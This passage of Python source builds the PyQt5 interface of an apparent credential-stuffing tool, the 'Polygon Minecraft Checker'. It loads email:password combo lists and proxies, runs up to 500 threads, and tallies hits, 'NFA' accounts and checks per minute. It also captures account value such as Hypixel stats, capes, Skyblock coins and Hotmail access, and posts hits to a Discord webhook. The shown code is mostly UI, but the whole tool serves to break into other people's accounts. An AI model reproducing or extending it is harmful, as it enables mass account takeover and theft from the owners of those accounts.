                os.makedirs(fname_dir, exist_ok=True)
            errors_file = os.path.join(fname_dir, "Errors.txt")
            ensure_file_dir(errors_file)
            append_to_file(errors_file, f"Checker error: {str(e)}\n")
        except Exception as write_error:
            print(f"Error writing error log: {write_error}")
    finally:
        is_checking = False

# Removed all FastAPI endpoints - functionality moved to helper functions above
# PyQt5 UI will be created below

# PyQt5 Main Window Class  
class MinecraftCheckerUI(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("Polygon Minecraft Checker")
        self.setGeometry(100, 100, 1600, 950)
        self.setMinimumSize(1200, 700)
        self.setAutoFillBackground(True)
        
        # Apply dark green theme
        self.setStyleSheet("""
            QMainWindow, QWidget {
                background-color: #032c22;
                color: #d1fae5;
                font-family: "Arial";
                selection-background-color: #047857;
                selection-color: #ffffff;
            }
            QPushButton {
                background-color: #047857;
                color: #f8fafc;
                border: 1px solid #0f5132;
                padding: 8px 16px;
                border-radius: 4px;
                font-weight: bold;
            }
            QPushButton:hover {
                background-color: #059669;
            }
            QPushButton:pressed {
                background-color: #065f46;
            }
            QPushButton:disabled {
                background-color: #374151;
                color: #9ca3af;
            }
            QLineEdit, QTextEdit, QPlainTextEdit, QSpinBox, QComboBox {
                background-color: #04362c;
                color: #f0fdf4;
                border: 1px solid #0f5132;
                padding: 6px;
                border-radius: 4px;
                selection-background-color: #047857;
            }
            QLineEdit:disabled, QTextEdit:disabled, QSpinBox:disabled, QComboBox:disabled {
                background-color: #1f2a2e;
                color: #94a3b8;
                border: 1px solid #1f3b37;
            }
            QComboBox QAbstractItemView {
                background-color: #022c22;
                color: #f0fdf4;
                selection-background-color: #047857;
            }
            QTableWidget {
                background-color: #022c22;
                alternate-background-color: #03352a;
                color: #f0fdf4;
                gridline-color: #0d4d40;
                border: 1px solid #047857;
                selection-background-color: #047857;
                selection-color: #ffffff;
            }
            QTableWidget::item {
                background-color: #022c22;
                color: #f0fdf4;
                padding: 8px;
            }
            QTableWidget::item:selected {
                background-color: #047857;
                color: #ffffff;
            }
            QHeaderView::section {
                background-color: #065f46;
                color: #f8fafc;
                padding: 6px;
                border: none;
            }
            QTableCornerButton::section {
                background-color: #065f46;
                border: none;
            }
            QProgressBar {
                border: 1px solid #047857;
                border-radius: 4px;
                text-align: center;
                color: #f8fafc;
                background-color: #022c22;
            }
            QProgressBar::chunk {
                background-color: #10b981;
                border-radius: 3px;
            }
            QCheckBox {
                color: #d1fae5;
            }
            QCheckBox::indicator {
                width: 18px;
                height: 18px;
                border: 2px solid #047857;
                border-radius: 3px;
                background-color: #065f46;
            }
            QCheckBox::indicator:checked {
                background-color: #10b981;
                border-color: #10b981;
            }
            QLabel {
                color: #d1fae5;
            }
            QGroupBox {
                border: 1px solid #0f5132;
                border-radius: 4px;
                margin-top: 10px;
                padding-top: 10px;
                background-color: #052f25;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 10px;
                padding: 0 5px;
                color: #10b981;
                font-weight: bold;
            }
            QTabWidget::pane {
                border: 1px solid #047857;
                border-radius: 4px;
                background-color: #043026;
            }
            QTabBar::tab {
                background-color: #065f46;
                color: #d1fae5;
                padding: 10px 20px;
                margin-right: 2px;
                border-top-left-radius: 4px;
                border-top-right-radius: 4px;
            }
            QTabBar::tab:selected {
                background-color: #047857;
                color: #10b981;
                font-weight: bold;
            }
            QTabBar::tab:hover {
                background-color: #059669;
            }
            QScrollArea, QScrollArea QWidget {
                background-color: #032c22;
            }
            QScrollBar:vertical, QScrollBar:horizontal {
                background: #022c22;
                border: 1px solid #0f5132;
                width: 12px;
                margin: 0px;
            }
            QScrollBar::handle:vertical, QScrollBar::handle:horizontal {
                background: #047857;
                border-radius: 5px;
            }
            QScrollBar::add-line, QScrollBar::sub-line {
                background: #022c22;
                border: none;
            }
        """)
        
        self.init_ui()
        self.load_settings()  # Load settings on startup
        # Keep stats timer bound to the main UI thread to avoid cross-thread warnings
        self.stats_timer = QTimer(self)
        self.stats_timer.timeout.connect(self.update_stats)
        self.stats_timer.start(500)  # Update every 500ms for more responsive table updates
        
        # Store combo data for mini tables
        self.bulk_combo_data = {}  # {email:password: {status, username, type, details}}
        self.single_combo_data = {}  # Same for single check
    
    def closeEvent(self, event):
        """Handle window close event - stop all processes and exit"""
        global is_checking
        
        # Stop statistics timer
        if hasattr(self, 'stats_timer') and self.stats_timer is not None:
            self.stats_timer.stop()
            self.stats_timer.deleteLater()
        
        # Stop checking if in progress
        with checking_lock:
            is_checking = False
        
        # Let Qt handle shutdown gracefully
        event.accept()
        
    def init_ui(self):
        central_widget = QWidget()
        self.setCentralWidget(central_widget)
        main_layout = QVBoxLayout(central_widget)
        main_layout.setContentsMargins(0, 0, 0, 0)
        main_layout.setSpacing(0)
        
        # Top bar with title and quick stats
        top_bar = self.create_top_bar()
        main_layout.addWidget(top_bar)
        
        # Main content area
        content_layout = QHBoxLayout()
        content_layout.setContentsMargins(10, 10, 10, 10)
        content_layout.setSpacing(10)
        
        # Left sidebar with stats
        sidebar = self.create_sidebar()
        content_layout.addWidget(sidebar)
        
        # Right panel with tabs
        right_panel = self.create_right_panel()
        content_layout.addWidget(right_panel, 4)  # Takes 4x the space of sidebar
        
        main_layout.addLayout(content_layout)
        
        # Store reference to tabs for programmatic switching
        self.main_tabs = None
        
    def create_sidebar(self):
        sidebar = QWidget()
        sidebar.setFixedWidth(280)
        sidebar.setAutoFillBackground(True)
        sidebar.setStyleSheet("background-color: #065f46; border-radius: 8px;")
        layout = QVBoxLayout(sidebar)
        layout.setContentsMargins(15, 15, 15, 15)
        layout.setSpacing(15)
        
        # Logo area with Polygon icon
        logo_widget = QWidget()
        logo_layout = QVBoxLayout(logo_widget)
        logo_layout.setContentsMargins(0, 0, 0, 0)
        logo_layout.setSpacing(10)
        
        # Try to load Polygon logo
        try:
            icon_label = QLabel()
            icon_pixmap = QPixmap()
            # Load icon from local file
            logo_path = os.path.join(get_base_dir(), "polygon_logo.png")
            if os.path.exists(logo_path):
                if not icon_pixmap.load(logo_path):
                    raise IOError("Failed to load logo image")
                icon_pixmap = icon_pixmap.scaled(200, 200, Qt.KeepAspectRatio, Qt.SmoothTransformation)
                icon_label.setPixmap(icon_pixmap)
                icon_label.setAlignment(Qt.AlignCenter)
                logo_layout.addWidget(icon_label)
            else:
                raise FileNotFoundError("Logo file not found")
        except Exception as e:
            # Fallback to text if icon fails to load
            title = QLabel("POLYGON")
            title.setFont(QFont("Arial", 20, QFont.Bold))
            title.setStyleSheet("color: #10b981;")
            title.setAlignment(Qt.AlignCenter)
            logo_layout.addWidget(title)
        
        subtitle = QLabel("Minecraft Checker")
        subtitle.setFont(QFont("Arial", 12))
        subtitle.setStyleSheet("color: #d1fae5;")
        subtitle.setAlignment(Qt.AlignCenter)
        logo_layout.addWidget(subtitle)
        layout.addWidget(logo_widget)
        
        # Statistics group
        stats_group = QGroupBox("Statistics")
        stats_group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 15px;
                padding-top: 15px;
                background-color: #064e3b;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 10px;
                padding: 0 8px;
                color: #10b981;
                font-weight: bold;
                font-size: 13px;
            }
        """)
        stats_layout = QVBoxLayout()
        stats_layout.setSpacing(10)
        
        self.stat_labels = {}
        stat_configs = [
            ("Checked", "#d1fae5"),
            ("Hits", "#10b981"),
            ("Bad", "#ef4444"),
            ("NFA", "#fbbf24"),
            ("CPM", "#3b82f6")
        ]
        
        for stat, color in stat_configs:
            stat_widget = QWidget()
            stat_widget.setStyleSheet(f"background-color: #064e3b; border-radius: 4px; padding: 8px;")
            hbox = QHBoxLayout(stat_widget)
            hbox.setContentsMargins(8, 8, 8, 8)
            label = QLabel(f"{stat}:")
            label.setStyleSheet("color: #d1fae5; font-size: 12px;")
            value = QLabel("0")
            value.setStyleSheet(f"font-weight: bold; color: {color}; font-size: 14px;")
            value.setAlignment(Qt.AlignRight | Qt.AlignVCenter)
            self.stat_labels[stat] = value
            hbox.addWidget(label)
            hbox.addStretch()
            hbox.addWidget(value)
            stats_layout.addWidget(stat_widget)
        
        stats_group.setLayout(stats_layout)
        layout.addWidget(stats_group)
        
        # Average Statistics section (below normal statistics)
        avg_stats_group = QGroupBox("Average Statistics")
        avg_stats_group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 15px;
                padding-top: 15px;
                background-color: #064e3b;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 10px;
                padding: 0 8px;
                color: #10b981;
                font-weight: bold;
                font-size: 14px;
            }
        """)
        avg_stats_layout = QVBoxLayout()
        avg_stats_layout.setSpacing(15)
        
        # Hitrate
        hitrate_widget = QWidget()
        hitrate_layout = QVBoxLayout(hitrate_widget)
        hitrate_layout.setContentsMargins(0, 0, 0, 0)
        hitrate_layout.setSpacing(5)
        hitrate_label = QLabel("Hitrate")
        hitrate_label.setStyleSheet("color: #d1fae5; font-size: 12px;")
        hitrate_label.setAlignment(Qt.AlignCenter)
        self.avg_hitrate_label = QLabel("0.00%")
        self.avg_hitrate_label.setFont(QFont("Arial", 18, QFont.Bold))
        self.avg_hitrate_label.setStyleSheet("color: #10b981;")
        self.avg_hitrate_label.setAlignment(Qt.AlignCenter)
        hitrate_layout.addWidget(hitrate_label)
        hitrate_layout.addWidget(self.avg_hitrate_label)
        avg_stats_layout.addWidget(hitrate_widget)
        
        # Capes Hitrate
        capes_hitrate_widget = QWidget()
        capes_hitrate_layout = QVBoxLayout(capes_hitrate_widget)
        capes_hitrate_layout.setContentsMargins(0, 0, 0, 0)
        capes_hitrate_layout.setSpacing(5)
        capes_hitrate_label = QLabel("Capes Hitrate")
        capes_hitrate_label.setStyleSheet("color: #d1fae5; font-size: 12px;")
        capes_hitrate_label.setAlignment(Qt.AlignCenter)
        self.avg_capes_hitrate_label = QLabel("0.00%")
        self.avg_capes_hitrate_label.setFont(QFont("Arial", 18, QFont.Bold))
        self.avg_capes_hitrate_label.setStyleSheet("color: #10b981;")
        self.avg_capes_hitrate_label.setAlignment(Qt.AlignCenter)
        capes_hitrate_layout.addWidget(capes_hitrate_label)
        capes_hitrate_layout.addWidget(self.avg_capes_hitrate_label)
        avg_stats_layout.addWidget(capes_hitrate_widget)
        
        avg_stats_group.setLayout(avg_stats_layout)
        layout.addWidget(avg_stats_group)
        
        layout.addStretch()
        return sidebar
        
    def create_right_panel(self):
        widget = QWidget()
        widget.setAutoFillBackground(True)
        layout = QVBoxLayout(widget)
        layout.setContentsMargins(0, 0, 0, 0)
        layout.setSpacing(0)
        
        # Tabs for different views
        tabs = QTabWidget()
        tabs.setAutoFillBackground(True)
        tabs.setStyleSheet("""
            QTabWidget::pane {
                border: 1px solid #047857;
                border-radius: 4px;
                background-color: #064e3b;
            }
            QTabBar::tab {
                background-color: #065f46;
                color: #d1fae5;
                padding: 10px 20px;
                margin-right: 2px;
                border-top-left-radius: 4px;
                border-top-right-radius: 4px;
            }
            QTabBar::tab:selected {
                background-color: #047857;
                color: #10b981;
                font-weight: bold;
            }
            QTabBar::tab:hover {
                background-color: #059669;
            }
        """)
        
        tabs.addTab(self.create_bulk_check_tab(), "Bulk Check")
        tabs.addTab(self.create_single_check_tab(), "Single Check")
        tabs.addTab(self.create_settings_tab(), "Settings")
        tabs.addTab(self.create_results_tab(), "Results")
        
        self.main_tabs = tabs  # Store reference for programmatic switching
        layout.addWidget(tabs)
        return widget
    
    def configure_table(self, table, row_height=34):
        """Ensure tables keep comfortable row heights and header behavior."""
        header = table.verticalHeader()
        header.setDefaultSectionSize(row_height)
        header.setMinimumSectionSize(row_height)
        table.horizontalHeader().setHighlightSections(False)
        table.setWordWrap(False)
        
    def create_top_bar(self):
        widget = QWidget()
        widget.setStyleSheet("background-color: #065f46; padding: 12px; border-bottom: 2px solid #047857;")
        layout = QHBoxLayout(widget)
        layout.setContentsMargins(15, 10, 15, 10)
        layout.setSpacing(15)
        
        # ASCII art logo instead of image
        try:
            # Get ASCII art of Polygon logo
            polygon_ascii = image_to_ascii(POLYGON_LOGO_PATH, width=20)
            if polygon_ascii:
                ascii_label = QLabel(polygon_ascii)
                ascii_label.setFont(QFont("Courier", 8))
                ascii_label.setStyleSheet("color: #10b981; font-family: monospace;")
                ascii_label.setAlignment(Qt.AlignLeft | Qt.AlignVCenter)
                layout.addWidget(ascii_label)
            else:
                raise Exception("Failed to generate ASCII art")
        except Exception as e:
            # Fallback to text if ASCII art fails
            title = QLabel("Polygon MINECRAFT Checker")
            title.setFont(QFont("Arial", 32, QFont.Bold))
            layout.addWidget(title)
        
        layout.addStretch()
        
        # Quick stats in a more compact format
        self.top_stats = {}
        stats_container = QWidget()
        stats_layout = QHBoxLayout(stats_container)
        stats_layout.setSpacing(20)
        
        for stat in ["Total", "Checked", "Valid", "Invalid"]:
            stat_widget = QWidget()
            stat_layout = QVBoxLayout(stat_widget)
            stat_layout.setContentsMargins(0, 0, 0, 0)
            stat_layout.setSpacing(2)
            label = QLabel(stat)
            label.setStyleSheet("color: #9ca3af; font-size: 10px;")
            label.setAlignment(Qt.AlignCenter)
            value = QLabel("0")
            value.setStyleSheet("font-weight: bold; color: #10b981; font-size: 14px;")
            value.setAlignment(Qt.AlignCenter)
            self.top_stats[stat] = value
            stat_layout.addWidget(label)
            stat_layout.addWidget(value)
            stats_layout.addWidget(stat_widget)
        
        layout.addWidget(stats_container)
        
        # Progress bar
        self.progress_bar = QProgressBar()
        self.progress_bar.setMaximum(100)
        self.progress_bar.setMinimum(0)
        self.progress_bar.setTextVisible(True)
        self.progress_bar.setFixedWidth(200)
        self.progress_bar.setStyleSheet("""
            QProgressBar {
                border: 1px solid #047857;
                border-radius: 4px;
                text-align: center;
                color: white;
                font-weight: bold;
                height: 20px;
            }
            QProgressBar::chunk {
                background-color: #10b981;
                border-radius: 3px;
            }
        """)
        layout.addWidget(self.progress_bar)
        
        # CPM label
        cpm_label = QLabel("CPM: 0")
        cpm_label.setStyleSheet("font-weight: bold; color: #3b82f6; font-size: 13px;")
        cpm_label.setFixedWidth(80)
        self.cpm_label = cpm_label
        layout.addWidget(cpm_label)
        
        return widget
        
    def create_bulk_check_tab(self):
        widget = QWidget()
        layout = QVBoxLayout(widget)
        layout.setContentsMargins(15, 15, 15, 15)
        layout.setSpacing(15)
        
        # Title
        title = QLabel("Bulk Account Checker")
        title.setFont(QFont("Arial", 18, QFont.Bold))
        title.setStyleSheet("color: #10b981; padding-bottom: 10px;")
        layout.addWidget(title)
        
        # File selection and Configuration side by side
        top_row = QHBoxLayout()
        top_row.setSpacing(15)
        
        # File selection section
        file_group = QGroupBox("File Selection")
        file_group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 10px;
                padding-top: 20px;
                background-color: #065f46;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 15px;
                padding: 0 10px;
                color: #10b981;
                font-weight: bold;
                font-size: 14px;
            }
        """)
        file_layout = QVBoxLayout()
        file_layout.setSpacing(12)
        
        # Combo file with better styling
        combo_container = QWidget()
        combo_container.setStyleSheet("background-color: #064e3b; border-radius: 4px; padding: 10px;")
        combo_layout = QVBoxLayout(combo_container)
        combo_layout.setContentsMargins(10, 8, 10, 8)
        combo_label = QLabel("Combo File:")
        combo_label.setStyleSheet("color: #d1fae5; font-weight: bold; margin-bottom: 5px;")
        self.combo_file_label = QLabel("No file selected")
        self.combo_file_label.setStyleSheet("color: #9ca3af; font-size: 11px; padding: 5px;")
        combo_btn = QPushButton("Browse Combo File")
        combo_btn.setStyleSheet("background-color: #047857; padding: 8px;")
        combo_btn.clicked.connect(self.select_combo_file)
        combo_layout.addWidget(combo_label)
        combo_layout.addWidget(self.combo_file_label)
        combo_layout.addWidget(combo_btn)
        file_layout.addWidget(combo_container)
        
        # Proxy file
        proxy_container = QWidget()
        proxy_container.setStyleSheet("background-color: #064e3b; border-radius: 4px; padding: 10px;")
        proxy_layout = QVBoxLayout(proxy_container)
        proxy_layout.setContentsMargins(10, 8, 10, 8)
        proxy_label = QLabel("Proxy File (Optional):")
        proxy_label.setStyleSheet("color: #d1fae5; font-weight: bold; margin-bottom: 5px;")
        self.proxy_file_label = QLabel("No file selected")
        self.proxy_file_label.setStyleSheet("color: #9ca3af; font-size: 11px; padding: 5px;")
        proxy_btn = QPushButton("Browse Proxy File")
        proxy_btn.setStyleSheet("background-color: #047857; padding: 8px;")
        proxy_btn.clicked.connect(self.select_proxy_file)
        proxy_layout.addWidget(proxy_label)
        proxy_layout.addWidget(self.proxy_file_label)
        proxy_layout.addWidget(proxy_btn)
        file_layout.addWidget(proxy_container)
        
        file_group.setLayout(file_layout)
        top_row.addWidget(file_group, 1)
        
        # Configuration section
        config_group = QGroupBox("Configuration")
        config_group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 10px;
                padding-top: 20px;
                background-color: #065f46;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 15px;
                padding: 0 10px;
                color: #10b981;
                font-weight: bold;
                font-size: 14px;
            }
        """)
        config_layout = QVBoxLayout()
        config_layout.setSpacing(15)
        
        # Proxy type
        proxy_type_container = QWidget()
        proxy_type_layout = QHBoxLayout(proxy_type_container)
        proxy_type_layout.setContentsMargins(0, 0, 0, 0)
        proxy_type_label = QLabel("Proxy Type:")
        proxy_type_label.setStyleSheet("color: #d1fae5; font-weight: bold; min-width: 100px;")
        self.proxy_type_combo = QComboBox()
        self.proxy_type_combo.addItems(["None", "HTTP/S", "SOCKS4", "SOCKS5"])
        self.proxy_type_combo.setStyleSheet("padding: 8px;")
        proxy_type_layout.addWidget(proxy_type_label)
        proxy_type_layout.addWidget(self.proxy_type_combo)
        config_layout.addWidget(proxy_type_container)
        
        # Threads
        threads_container = QWidget()
        threads_layout = QHBoxLayout(threads_container)
        threads_layout.setContentsMargins(0, 0, 0, 0)
        threads_label = QLabel("Threads:")
        threads_label.setStyleSheet("color: #d1fae5; font-weight: bold; min-width: 100px;")
        self.threads_spin = QSpinBox()
        self.threads_spin.setMinimum(1)
        self.threads_spin.setMaximum(500)
        self.threads_spin.setValue(100)
        self.threads_spin.setStyleSheet("padding: 8px;")
        threads_layout.addWidget(threads_label)
        threads_layout.addWidget(self.threads_spin)
        threads_layout.addStretch()
        config_layout.addWidget(threads_container)
        
        config_group.setLayout(config_layout)
        top_row.addWidget(config_group, 1)
        
        layout.addLayout(top_row)
        
        # Start button - prominent
        self.start_btn = QPushButton("START CHECKING")
        self.start_btn.setStyleSheet("""
            background-color: #10b981;
            color: white;
            font-size: 16px;
            font-weight: bold;
            padding: 15px;
            border-radius: 6px;
        """)
        self.start_btn.clicked.connect(self.start_bulk_check)
        layout.addWidget(self.start_btn)
        
        # Mini results table
        results_group = QGroupBox("Live Results")
        results_group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 10px;
                padding-top: 20px;
                background-color: #065f46;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 15px;
                padding: 0 10px;
                color: #10b981;
                font-weight: bold;
                font-size: 14px;
            }
        """)
        results_layout = QVBoxLayout()
        
        self.bulk_mini_table = QTableWidget()
        self.bulk_mini_table.setColumnCount(15)
        self.bulk_mini_table.setHorizontalHeaderLabels([
            "ID", "Email", "Password", "Status", "Username", 
            "Account Type", "Hypixel Name", "Hypixel Level", "Capes",
            "Email Access", "Skyblock Coins", "Bedwars Stars", "Banned", "Donut SMP", "Details"
        ])
        self.bulk_mini_table.setMaximumHeight(300)
        self.bulk_mini_table.setSelectionBehavior(QTableWidget.SelectRows)
        self.bulk_mini_table.setAlternatingRowColors(True)
        self.bulk_mini_table.setSortingEnabled(True)
        self.bulk_mini_table.horizontalHeader().setStretchLastSection(True)
        self.bulk_mini_table.setColumnWidth(0, 50)   # ID
        self.bulk_mini_table.setColumnWidth(1, 180)  # Email
        self.bulk_mini_table.setColumnWidth(2, 120)  # Password
        self.bulk_mini_table.setColumnWidth(3, 80)   # Status
        self.bulk_mini_table.setColumnWidth(4, 120)  # Username
        self.bulk_mini_table.setColumnWidth(5, 150)  # Account Type
        self.bulk_mini_table.setColumnWidth(6, 120)  # Hypixel Name
        self.bulk_mini_table.setColumnWidth(7, 100)  # Hypixel Level
        self.bulk_mini_table.setColumnWidth(8, 100)  # Capes
        self.bulk_mini_table.setColumnWidth(9, 100)  # Email Access
        self.bulk_mini_table.setColumnWidth(10, 120)  # Skyblock Coins
        self.bulk_mini_table.setColumnWidth(11, 100)  # Bedwars Stars
        self.bulk_mini_table.setColumnWidth(12, 80)   # Banned
        self.bulk_mini_table.setColumnWidth(13, 110)  # Donut SMP
        
        self.configure_table(self.bulk_mini_table, row_height=32)
        results_layout.addWidget(self.bulk_mini_table)
        results_group.setLayout(results_layout)
        layout.addWidget(results_group)
        
        layout.addStretch()
        return widget
        
    def create_single_check_tab(self):
        widget = QWidget()
        layout = QVBoxLayout(widget)
        layout.setContentsMargins(15, 15, 15, 15)
        layout.setSpacing(15)
        
        # Title
        title = QLabel("Single Account Checker")
        title.setFont(QFont("Arial", 18, QFont.Bold))
        title.setStyleSheet("color: #10b981; padding-bottom: 10px;")
        layout.addWidget(title)
        
        group = QGroupBox("Account Information")
        group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 10px;
                padding-top: 20px;
                background-color: #065f46;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 15px;
                padding: 0 10px;
                color: #10b981;
                font-weight: bold;
                font-size: 14px;
            }
        """)
        group_layout = QVBoxLayout()
        group_layout.setSpacing(15)
        
        # Email input
        email_container = QWidget()
        email_layout = QVBoxLayout(email_container)
        email_layout.setContentsMargins(0, 0, 0, 0)
        email_label = QLabel("Username:")
        email_label.setStyleSheet("color: #d1fae5; font-weight: bold; margin-bottom: 5px;")
        self.single_email = QLineEdit()
        self.single_email.setPlaceholderText("email@example.com")
        self.single_email.setStyleSheet("padding: 10px; font-size: 13px;")
        email_layout.addWidget(email_label)
        email_layout.addWidget(self.single_email)
        group_layout.addWidget(email_container)
        
        # Password input
        pass_container = QWidget()
        pass_layout = QVBoxLayout(pass_container)
        pass_layout.setContentsMargins(0, 0, 0, 0)
        pass_label = QLabel("Password:")
        pass_label.setStyleSheet("color: #d1fae5; font-weight: bold; margin-bottom: 5px;")
        self.single_password = QLineEdit()
        self.single_password.setEchoMode(QLineEdit.Password)
        self.single_password.setPlaceholderText("Enter password")
        self.single_password.setStyleSheet("padding: 10px; font-size: 13px;")
        pass_layout.addWidget(pass_label)
        pass_layout.addWidget(self.single_password)
        group_layout.addWidget(pass_container)
        
        # Check button
        check_btn = QPushButton("CHECK ACCOUNT")
        check_btn.setStyleSheet("""
            background-color: #10b981;
            color: white;
            font-size: 14px;
            font-weight: bold;
            padding: 12px;
            border-radius: 6px;
        """)
        check_btn.clicked.connect(self.check_single)
        group_layout.addWidget(check_btn)
        
        group.setLayout(group_layout)
        layout.addWidget(group)
        
        # Mini results table for single check
        mini_results_group = QGroupBox("Live Results")
        mini_results_group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 10px;
                padding-top: 20px;
                background-color: #065f46;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 15px;
                padding: 0 10px;
                color: #10b981;
                font-weight: bold;
                font-size: 14px;
            }
        """)
        mini_results_layout = QVBoxLayout()
        
        self.single_mini_table = QTableWidget()
        self.single_mini_table.setColumnCount(15)
        self.single_mini_table.setHorizontalHeaderLabels([
            "ID", "Email", "Password", "Status", "Username", 
            "Account Type", "Hypixel Name", "Hypixel Level", "Capes",
            "Email Access", "Skyblock Coins", "Bedwars Stars", "Banned", "Donut SMP", "Details"
        ])
        self.single_mini_table.setMaximumHeight(200)
        self.single_mini_table.setSelectionBehavior(QTableWidget.SelectRows)
        self.single_mini_table.setAlternatingRowColors(True)
        self.single_mini_table.setSortingEnabled(True)
        self.single_mini_table.horizontalHeader().setStretchLastSection(True)
        self.single_mini_table.setColumnWidth(0, 50)   # ID
        self.single_mini_table.setColumnWidth(1, 180)  # Email
        self.single_mini_table.setColumnWidth(2, 120)  # Password
        self.single_mini_table.setColumnWidth(3, 80)   # Status
        self.single_mini_table.setColumnWidth(4, 120)  # Username
        self.single_mini_table.setColumnWidth(5, 150)  # Account Type
        self.single_mini_table.setColumnWidth(6, 120)  # Hypixel Name
        self.single_mini_table.setColumnWidth(7, 100)  # Hypixel Level
        self.single_mini_table.setColumnWidth(8, 100)  # Capes
        self.single_mini_table.setColumnWidth(9, 100)  # Email Access
        self.single_mini_table.setColumnWidth(10, 120)  # Skyblock Coins
        self.single_mini_table.setColumnWidth(11, 100)  # Bedwars Stars
        self.single_mini_table.setColumnWidth(12, 80)   # Banned
        self.single_mini_table.setColumnWidth(13, 110)  # Donut SMP
        
        self.configure_table(self.single_mini_table, row_height=32)
        mini_results_layout.addWidget(self.single_mini_table)
        mini_results_group.setLayout(mini_results_layout)
        layout.addWidget(mini_results_group)
        
        layout.addStretch()
        return widget
        
    def create_settings_tab(self):
        widget = QWidget()
        layout = QVBoxLayout(widget)
        layout.setContentsMargins(15, 15, 15, 15)
        layout.setSpacing(15)
        
        # Title
        title = QLabel("Application Settings")
        title.setFont(QFont("Arial", 18, QFont.Bold))
        title.setStyleSheet("color: #10b981; padding-bottom: 10px;")
        layout.addWidget(title)
        
        # Webhook settings
        webhook_group = QGroupBox("Discord Webhook Settings")
        webhook_group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 10px;
                padding-top: 20px;
                background-color: #065f46;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 15px;
                padding: 0 10px;
                color: #10b981;
                font-weight: bold;
                font-size: 14px;
            }
        """)
        webhook_layout = QVBoxLayout()
        webhook_layout.setSpacing(12)
        
        webhook_url_label = QLabel("Webhook URL:")
        webhook_url_label.setStyleSheet("color: #d1fae5; font-weight: bold;")
        self.webhook_url = QLineEdit()
        self.webhook_url.setPlaceholderText("https://discord.com/api/webhooks/...")
        self.webhook_url.setStyleSheet("padding: 10px; font-size: 12px;")
        webhook_layout.addWidget(webhook_url_label)
        webhook_layout.addWidget(self.webhook_url)
        
        webhook_btn_layout = QHBoxLayout()
        webhook_btn_layout.setSpacing(10)
        test_webhook_btn = QPushButton("Test Webhook")
        test_webhook_btn.setStyleSheet("background-color: #3b82f6; padding: 8px;")
        test_webhook_btn.clicked.connect(self.test_webhook)
        save_webhook_btn = QPushButton("Save Webhook")
        save_webhook_btn.setStyleSheet("background-color: #047857; padding: 8px;")
        save_webhook_btn.clicked.connect(self.save_webhook)
        webhook_btn_layout.addWidget(test_webhook_btn)
        webhook_btn_layout.addWidget(save_webhook_btn)
        webhook_btn_layout.addStretch()
        webhook_layout.addLayout(webhook_btn_layout)
        
        # Checkboxes in a grid
        checkbox_container = QWidget()
        checkbox_layout = QVBoxLayout(checkbox_container)
        checkbox_layout.setContentsMargins(0, 10, 0, 0)
        checkbox_layout.setSpacing(8)
        
        self.use_embed = QCheckBox("Use Embed Format")
        self.ping_everyone = QCheckBox("Ping @everyone on Hit")
        
        for cb in [self.use_embed, self.ping_everyone]:
            cb.setStyleSheet("color: #d1fae5; font-size: 12px;")
            checkbox_layout.addWidget(cb)
        
        webhook_layout.addWidget(checkbox_container)
        webhook_group.setLayout(webhook_layout)
        layout.addWidget(webhook_group)
        
        # Data captures
        captures_group = QGroupBox("Data Capture Settings")
        captures_group.setStyleSheet("""
            QGroupBox {
                border: 2px solid #047857;
                border-radius: 6px;
                margin-top: 10px;
                padding-top: 20px;
                background-color: #065f46;
            }
            QGroupBox::title {
                subcontrol-origin: margin;
                left: 15px;
                padding: 0 10px;
                color: #10b981;
                font-weight: bold;
                font-size: 14px;
            }
        """)
        captures_layout = QVBoxLayout()
        captures_layout.setSpacing(8)
        
        self.capture_boxes = {}
        captures = [
            ("hypixelname", "Hypixel Name"),
            ("hypixellevel", "Hypixel Level"),
            ("hypixelfirstlogin", "First Hypixel Login"),
            ("hypixellastlogin", "Last Hypixel Login"),
            ("optifinecape", "Optifine Cape"),
            ("mcapes", "Minecraft Capes"),
            ("access", "Working Hotmail Access"),
            ("hypixelsbcoins", "Hypixel Skyblock Coins"),
            ("hypixelbwstars", "Hypixel Bedwars Stars"),
            ("namechange", "Name Change Availability"),
            ("donutcheck", "Donut SMP Check")
        ]
        
        for key, label in captures:
            cb = QCheckBox(label)
            cb.setStyleSheet("color: #d1fae5; font-size: 12px;")
            self.capture_boxes[key] = cb
            captures_layout.addWidget(cb)
        
        captures_group.setLayout(captures_layout)
        layout.addWidget(captures_group)
        
        # Save button
        save_btn = QPushButton("SAVE ALL SETTINGS")
        save_btn.setStyleSheet("""
            background-color: #10b981;
            color: white;
            font-size: 16px;
            font-weight: bold;
            padding: 15px;
            border-radius: 6px;
        """)
        save_btn.clicked.connect(self.save_settings)
        layout.addWidget(save_btn)
        
        layout.addStretch()
        return widget
        
    def create_results_tab(self):
        widget = QWidget()
        layout = QVBoxLayout(widget)
        layout.setContentsMargins(10, 10, 10, 10)
        layout.setSpacing(10)
        
        # Filter and search bar
        filter_widget = QWidget()
        filter_widget.setStyleSheet("background-color: #065f46; border-radius: 4px; padding: 8px;")
        filter_layout = QHBoxLayout(filter_widget)
        filter_layout.setContentsMargins(10, 8, 10, 8)
        
        filter_layout.addWidget(QLabel("Filter:"))
        self.filter_combo = QComboBox()
        self.filter_combo.addItems(["All", "Valid", "Invalid", "NFA", "Xbox Game Pass"])
        self.filter_combo.setFixedWidth(150)
